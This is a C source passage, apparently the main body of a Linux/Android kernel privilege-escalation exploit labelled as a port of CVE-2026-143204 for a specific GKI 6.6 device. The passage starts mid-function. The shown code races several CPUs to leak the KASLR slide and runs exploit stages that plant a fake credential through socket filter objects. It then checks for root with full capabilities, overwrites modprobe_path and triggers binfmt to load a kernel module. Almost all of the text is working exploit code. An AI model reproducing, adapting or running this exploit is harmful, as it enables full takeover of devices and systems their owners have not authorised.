	char *const argv[] = { (char *)DFROOT_TRIGGER, NULL };
	char *const envp[] = { (char *)"PATH=/system/bin", NULL };
	int error_number;

	error_number = uar_write_file(DFROOT_TRIGGER, magic, sizeof(magic), 0755);
	if (error_number != 0) {
		printf("UAR: trigger staging failed: %s\n", strerror(error_number));
		return;
	}
	(void)execve(DFROOT_TRIGGER, argv, envp);
	printf("UAR: binfmt trigger returned: %s\n", strerror(errno));
}

static bool uar_wait_marker(unsigned int milliseconds)
{
	unsigned int waited;

	for (waited = 0; waited < milliseconds / 100U; waited++) {
		if (access("/dev/dfm0", F_OK) == 0)
			return true;
		usleep(100000);
	}
	return access("/dev/dfm0", F_OK) == 0;
}

static _Noreturn void uar_success(void)
{
	int marker = open("/dev/df", O_CREAT | O_WRONLY | O_CLOEXEC, 0600);

	if (marker >= 0)
		close(marker);
	printf("UAR: SUCCESS - kernel module ran bootstrap\n");
	fflush(stdout);
	/* The fake cred lives inside a source-filter object. Keep this
	 * process alive so its sockets are never torn down while the
	 * credential is still current. The Java side stops at EOF. */
	(void)setsid();
	close(STDOUT_FILENO);
	close(STDERR_FILENO);
	for (;;)
		pause();
}

static _Noreturn void uar_handoff(unsigned int stage_index)
{
	int error_number;
	int tmp_ready;
	int app_ready;

	printf("=== handoff ===\n");
	printf("UAR: root=%u euid=%u stage=%u\n", (unsigned int)getuid(),
	       (unsigned int)geteuid(), stage_index + 1U);
	fflush(stdout);

	tmp_ready = (uar_stage_ko_at(UAR_TMP_KO) == 0 &&
		     uar_stage_script_at(UAR_TMP_SCRIPT, UAR_TMP_KO) == 0);
	app_ready = (uar_stage_ko_at(DFROOT_KO) == 0 &&
		     uar_stage_script_at(DFROOT_SCRIPT, DFROOT_KO) == 0);

	if (tmp_ready && uar_write_modprobe_path(UAR_TMP_SCRIPT) == 0) {
		printf("UAR: modprobe_path -> %s, triggering binfmt\n",
		       UAR_TMP_SCRIPT);
		fflush(stdout);
		uar_trigger_module();
		if (uar_wait_marker(3000U))
			uar_success();
	}
	if (app_ready && uar_write_modprobe_path(DFROOT_SCRIPT) == 0) {
		printf("UAR: modprobe_path -> %s, triggering binfmt\n",
		       DFROOT_SCRIPT);
		fflush(stdout);
		uar_trigger_module();
		if (uar_wait_marker(5000U))
			uar_success();
	}

	error_number = uar_try_finit_module_at(tmp_ready ? UAR_TMP_KO : DFROOT_KO);
	printf("UAR: finit_module result: %s\n",
	       error_number == 0 ? "ok" : strerror(error_number));
	fflush(stdout);
	if (uar_wait_marker(5000U))
		uar_success();
	printf("UAR: FAILED - module did not run bootstrap\n");
	_exit(1);
}


static _Noreturn void full_emit_flag_and_pause(unsigned int stage_index)
{
	const uint64_t all_capabilities = UINT64_C(0x1ffffffffff);
	struct cred_snapshot proof;
	int have_proof;
	int ids_ok = 0;
	int caps_ok = 0;

	alarm(0);
	have_proof = (read_credentials(&proof) == 0 && proof.have_uid &&
		      proof.have_gid && proof.have_cap_prm && proof.have_cap_eff);
	if (have_proof) {
		unsigned int index;

		ids_ok = 1;
		for (index = 0; index < 4U; index++)
			if (proof.uid[index] != 0U || proof.gid[index] != 0U)
				ids_ok = 0;
		caps_ok = (proof.cap_prm == all_capabilities &&
			   proof.cap_eff == all_capabilities);
	}
	if (have_proof)
		printf("ROOT_PROOF uid=%u/%u/%u/%u capprm=%011" PRIx64
		       " capeff=%011" PRIx64 " ids_all_zero=%d caps_full=%d\n",
		       proof.uid[0], proof.uid[1], proof.uid[2], proof.uid[3],
		       proof.cap_prm, proof.cap_eff, ids_ok, caps_ok);
	else
		printf("ROOT_PROOF status=unavailable\n");
	uar_handoff(stage_index);
}

int main(int argc, char **argv)
{
	struct distinct_config config;
	struct full_leak_stage leak_stages[FULL_LEAK_MAX_STAGES];
	struct full_exploit_stage warmup_stage;
	struct full_exploit_stage exploit_stages[FULL_FINAL_MAX_STAGES];
	struct sock_filter *filter;
	uint64_t start_ns;
	uint64_t slide = 0;
	unsigned int cpu_count;
	unsigned int stage_index;
	int cpu_ring[4];
	int old_cpu;
	int morph_cpu;
	int v_cpu;
	int q_cpu;
	int error_number;
	bool have_slide = false;

	(void)argc;
	(void)argv;
	setvbuf(stdout, NULL, _IOLBF, 0);
	printf("UAR: CVE-2026-143204 port for DFRoot (NX789J GKI 6.6 profiles)\n");
	{
		struct rlimit nofile;

		if (getrlimit(RLIMIT_NOFILE, &nofile) == 0 &&
		    nofile.rlim_cur < nofile.rlim_max) {
			nofile.rlim_cur = nofile.rlim_max;
			(void)setrlimit(RLIMIT_NOFILE, &nofile);
		}
	}

	error_number = uar_check_kernel();
	if (error_number != 0)
		return EXIT_FAILURE;

	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	config.delay_us = DISTINCT_DEFAULT_DELAY_US;
	config.lead_ns = DISTINCT_DEFAULT_LEAD_NS;
	config.q_lag_ns = DISTINCT_DEFAULT_Q_LAG_NS;
	config.v_lag_ns = DISTINCT_DEFAULT_V_LAG_NS;
	config.x_divs = DISTINCT_DEFAULT_X_DIVS;
	config.port_offset = 0U;
	memset(leak_stages, 0, sizeof(leak_stages));
	memset(&warmup_stage, 0, sizeof(warmup_stage));
	memset(exploit_stages, 0, sizeof(exploit_stages));
	install_signal_handlers();
	start_ns = monotonic_ns();
	global_deadline_ns = start_ns +
		(uint64_t)GLOBAL_RUNTIME_SEC * UINT64_C(1000000000);
	alarm(GLOBAL_RUNTIME_SEC);

	error_number = check_inherited_fds();
	if (error_number != 0)
		fprintf(stderr, "note: inherited fd audit: %s (continuing)\n",
			strerror(error_number));
	error_number = check_initial_namespaces();
	if (error_number != 0)
		fprintf(stderr, "note: namespace check: %s (continuing)\n",
			strerror(error_number));
	error_number = check_loopback_up();
	if (error_number != 0)
		fprintf(stderr, "note: loopback check: %s (continuing)\n",
			strerror(error_number));
	distinct_choose_cpus(&old_cpu, &morph_cpu, &v_cpu, &q_cpu,
			     &cpu_count);
	if (cpu_count < 4U) {
		fprintf(stderr, "UAR: four usable CPUs required, %u available\n",
			cpu_count);
		return EXIT_FAILURE;
	}
	cpu_ring[0] = old_cpu;
	cpu_ring[1] = morph_cpu;
	cpu_ring[2] = v_cpu;
	cpu_ring[3] = q_cpu;

	filter = distinct_build_hot_filter(config.x_divs);
	if (filter == NULL) {
		perror("UAR: build hot filter");
		return EXIT_FAILURE;
	}

	printf("=== leak ===\n");
	fflush(stdout);
	for (stage_index = 0; stage_index < FULL_LEAK_MAX_STAGES;
	     stage_index++) {
		unsigned int rotation = stage_index & 3U;
		int leak_old_cpu = cpu_ring[rotation];
		int leak_morph_cpu = cpu_ring[(rotation + 1U) & 3U];
		int leak_v_cpu = cpu_ring[(rotation + 2U) & 3U];
		int leak_q_cpu = cpu_ring[(rotation + 3U) & 3U];

		printf("UAR: leak stage %u\n", stage_index + 1U);
		fflush(stdout);
		if (full_run_leak_stage(&leak_stages[stage_index], stage_index,
					&config, filter, leak_old_cpu,
					leak_morph_cpu, leak_v_cpu, leak_q_cpu,
					&slide)) {
			have_slide = true;
			break;
		}
	}
	if (!have_slide) {
		fprintf(stderr, "UAR: all leak stages exhausted\n");
		return EXIT_FAILURE;
	}
	printf("UAR: KASLR slide 0x%llx\n", (unsigned long long)slide);
	fflush(stdout);

	(void)full_run_exploit_stage(&warmup_stage, 0U, true, &config, filter,
				     cpu_ring[1], cpu_ring[2], cpu_ring[3],
				     cpu_ring[0], slide);

	printf("=== final ===\n");
	fflush(stdout);
	for (stage_index = 0; stage_index < FULL_FINAL_MAX_STAGES;
	     stage_index++) {
		unsigned int rotation = stage_index + 2U;
		int final_old_cpu = cpu_ring[rotation & 3U];
		int final_morph_cpu = cpu_ring[(rotation + 1U) & 3U];
		int final_v_cpu = cpu_ring[(rotation + 2U) & 3U];
		int final_q_cpu = cpu_ring[(rotation + 3U) & 3U];

		printf("UAR: final stage %u\n", stage_index + 1U);
		fflush(stdout);
		if (full_run_exploit_stage(&exploit_stages[stage_index],
					   stage_index, false, &config, filter,
					   final_old_cpu, final_morph_cpu,
					   final_v_cpu, final_q_cpu,
					   slide))
			full_emit_flag_and_pause(stage_index);
	}
	fprintf(stderr, "UAR: all final stages exhausted\n");
	return EXIT_FAILURE;
}
